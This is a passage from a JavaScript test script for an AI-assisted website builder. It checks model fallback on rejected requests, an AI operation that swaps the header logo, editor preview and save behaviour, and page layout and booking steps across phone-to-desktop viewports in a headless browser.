  const fake = (fails) => { let n = 0; const go = (r) => ({ finalMessage: async () => { tries.push(r); if (n++ < fails) { const e = new Error("bad"); e.status = 400; throw e; } return { stop_reason: "tool_use", content: [], model: r.model }; } });
    return { beta: { messages: { stream: go } }, messages: { stream: go } }; };
  const req = { model: A.SITE_AI_MODEL, messages: [{ role: "user", content: [{ type: "image", source: {} }, { type: "text", text: "hi" }] }] };
  const m2 = await BG.askModel(fake(2), req, true, undefined);
  ok("🔴 turned down twice: it asks the Opus before it, and still gets an answer", m2.model === A.SITE_AI_FALLBACK_MODEL && tries.length === 3 && tries[0].fallbacks === "default" && !tries[1].fallbacks);
  tries.length = 0; await BG.askModel(fake(3), req, true, undefined);
  ok("🔴 still turned down: it tries once more without the pictures, so one bad picture never stops him", tries.length === 4 && !tries[3].messages[0].content.some((c) => c.type === "image") && tries[3].messages[0].content.length === 1);
  let threw = null; try { await BG.askModel({ beta: { messages: { stream: () => ({ finalMessage: async () => { const e = new Error("down"); e.status = 500; throw e; } }) } } }, req, true, undefined); } catch (e) { threw = e; }
  ok("an outage is not stepped around (it is reported)", threw && threw.status === 500);
  console.error = quiet;
}

// ── 5b. Swapping the header logo (Bryson, 2026-12-29: "im trying to have the ai replace the logo from the main logo to the icon
// logo but its saying it cant") ─────────────────────────────────────────────────────────────────────────────
{
  const MAIN = `${U}logo-main.png`, ICON = `${U}logo-icon.png`;
  const withIcon = base({ brandLogo: MAIN, brand: { logoUrl: MAIN, iconUrl: ICON } }), noIcon = base({ brandLogo: MAIN, brand: { logoUrl: MAIN } });
  const sys = A.siteAISystem(withIcon, { photos: [] });
  ok("🔴 it knows there is a main logo AND an icon, and how to swap them", /main logo \(the full logo with the name\): yes; icon \(the small logo\): yes/.test(sys) && /use set_logo \(value main or icon\)/.test(sys)
    && /icon \(the small logo\): none yet, he uploads one in Assets/.test(A.siteAISystem(noIcon, { photos: [] })));
  const r = A.applySiteOps({ content: {} }, [{ op: "set_logo", value: "icon" }], { cl: withIcon });
  ok("🔴 asked for the icon, it puts the icon in the header", r.draft.headerLogo === "icon" && /Put the icon logo in the header/.test(r.done[0]));
  const n = A.applySiteOps({ content: {} }, [{ op: "set_logo", value: "icon" }], { cl: noIcon });
  ok("no icon yet: it says where to upload one, and changes nothing", !n.draft.headerLogo && /Upload one in Assets under Logos/.test(n.skipped[0]));
  ok("it sees which logo the header shows now", /Header logo: the icon\./.test(A.siteAIState({ draft: { headerLogo: "icon" } })) && /Header logo: the main logo\./.test(A.siteAIState({ draft: {} })));
  ok("set_logo is on its menu", A.SITE_AI_TOOL.input_schema.properties.changes.items.properties.op.enum.includes("set_logo"));
  const page = R.renderSite({ ...withIcon, website: { ...withIcon.website, headerLogo: "icon" } }, "home", { base: BASE });
  const hd = page.slice(page.indexOf("<header"), page.indexOf("</header>"));
  ok("🔴 the website header then shows the icon, not the main logo", hd.includes("logo-icon.png") && !hd.includes("logo-main.png"));
  ok("the job keeps the choice it was sent", /headerLogo: \(d0\.headerLogo \|\| \(cl\.website \|\| \{\}\)\.headerLogo\) === "icon" \? "icon" : "main"/.test(BGS));
  ok("🔴 the editor previews it, Save keeps it, Undo puts it back", /\.\.\.\(draft\.design\?\{design:draft\.design\}:\{\}\),\.\.\.\(draft\.headerLogo\?\{headerLogo:draft\.headerLogo\}:\{\}\)\}\};/.test(UI)
    && /history:seHistory\(snap,w\.history\),\.\.\.\(draft\.headerLogo\?\{headerLogo:draft\.headerLogo\}:\{\}\)/.test(UI) && /at:new Date\(\)\.toISOString\(\),headerLogo:w\.headerLogo\|\|"main"\}/.test(UI) && /\.\.\.\("headerLogo" in h\?\{headerLogo:h\.headerLogo\}:\{\}\)/.test(UI));
}

// ── 6. The OS ─────────────────────────────────────────────────────────────────────────────────────────────────
{
  ok("🔴 the first idea is a full custom build, then the next page", /built\?"Build the next page":"Build my website from scratch"/.test(UI) && /fully custom, not one of the templates/.test(UI));
  ok("🔴 it waits for a big build (and for the hourly check, since Claude answers now) and says it is still building", /const SITE_AI_CLAUDE_WAIT=2\*60\*60\*1000/.test(UI) && /Claude is building it \(\$\{clock\}\)/.test(UI));
  ok("🔴 a build still running when he refreshes or leaves is picked back up", /localStorage\.setItem\(jobKey,JSON\.stringify\(\{jobId,started(,auto:!!opts\.auto)?\}\)\)/.test(UI) && /if\(j&&j\.jobId&&Date\.now\(\)-Number\(j\.started\|\|0\)<SITE_AI_CLAUDE_WAIT\)/.test(UI) && /if\(left\) return;/.test(UI));
  ok("the editor's preview shows every page, the Book page too, and its own links move it", /const pvPages=\[\["","Home"\],\.\.\.SITE_PAGE_TABS\.slice\(1\),\.\.\.\(bookingOnOS\(preview\)\?\[\["book","Book"\]\]:\[\]\)/.test(UI) && /onPage=\{id=>setPvPage\(id==="home"\?"":id\)\}/.test(UI));
  ok("🔴 a preview's links only move that preview (two on one screen never steer each other)", /e\.source!==frame\.current\.contentWindow/.test(UI) && !/window\.addEventListener\("message",h\); return \(\)=>window\.removeEventListener\("message",h\); \},\[client\]\)/.test(UI));
  ok("he can see which pages the AI built", /A dot means the AI built that page from scratch/.test(UI) && /The AI built your home page from scratch, so these sections don't change it/.test(UI));
}

// ── 7. In a browser, at phone, tablet, laptop and desktop ──────────────────────────────────────────────────────
{
  const { chromium } = createRequire(import.meta.url)("playwright");
  const b = await chromium.launch();
  const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="1600" height="1200"><rect width="1600" height="1200" fill="#556"/></svg>`;
  for (const [w, h] of [[390, 844], [768, 1024], [1280, 800], [1600, 900]]) {
    const c = await b.newContext({ viewport: { width: w, height: h }, reducedMotion: "reduce", isMobile: w < 600, hasTouch: w < 600 });
    await c.route(/^https?:.*/, (r) => /supabase|\.(jpe?g|png|webp)/.test(r.request().url()) && !/\.mp4/.test(r.request().url()) ? r.fulfill({ contentType: "image/svg+xml", body: svg }) : r.abort());
    const p = await c.newPage();
    for (const [pg, html] of Object.entries(HTML)) {
      await p.setContent(html, { waitUntil: "load" });
      const bad = await p.evaluate(() => { const W = innerWidth, out = [];
        if (document.documentElement.scrollWidth > W + 1) out.push(`scrolls sideways (${document.documentElement.scrollWidth}px)`);
        for (const e of document.querySelectorAll("main *")) { const r = e.getBoundingClientRect(); if (r.width && (r.right > W + 1 || r.left < -1)) { let cl = false; for (let x = e.parentElement; x; x = x.parentElement) if (/hidden|clip/.test(getComputedStyle(x).overflowX)) { cl = true; break; } if (!cl) { out.push(`${e.tagName.toLowerCase()}.${e.className} runs off the side`); break; } } }
        const hd = document.querySelector(".hd"), ft = document.querySelector(".ft, footer");
        if (!hd || hd.getBoundingClientRect().height < 30) out.push("no header"); if (!ft) out.push("no footer");
        return out; });
      ok(`${pg} @${w}: fits, with the header and footer`, bad.length === 0, bad);
    }
    // The phone menu opens over the AI's page.
    if (w < 600) {
      await p.setContent(HTML.home, { waitUntil: "load" });
      const opened = await p.evaluate(() => { const bt = document.querySelector(".burger"); if (!bt) return "no menu button"; bt.click(); const m = document.querySelector(".mnav"); return m && m.classList.contains("open") ? "" : "the menu didn't open"; });
      ok(`the phone menu opens @${w}`, opened === "", opened);
    }
    // The booking steps work on the AI's Book page: pick a package, its add-ons appear (only the ones that go with it).
    await p.setContent(HTML.book, { waitUntil: "load" });
    const flow = await p.evaluate(async () => { const card = [...document.querySelectorAll(".bk-p")].find((x) => /Full Detail/.test(x.textContent)); if (!card) return "no package cards";
      card.click(); await new Promise((r) => setTimeout(r, 80)); const ads = document.querySelector("#bka"); if (!ads || ads.hidden) return "add-ons didn't show";
      const vis = [...ads.querySelectorAll(".bk-a")].filter((x) => getComputedStyle(x).display !== "none").map((x) => x.textContent);
      return vis.some((t) => /Engine Bay Clean/.test(t)) && vis.some((t) => /Pet Hair Removal/.test(t)) ? "" : "an add-on is missing: " + vis.join(" | "); });
    ok(`the booking steps work on the AI's Book page @${w}`, flow === "", flow);
    await c.close();
  }
  await b.close();
}

console.log(`${fail ? "✕" : "✓"} verify-site-custom-pages: ${pass} passed, ${fail} failed`);
if (fail) process.exit(1);
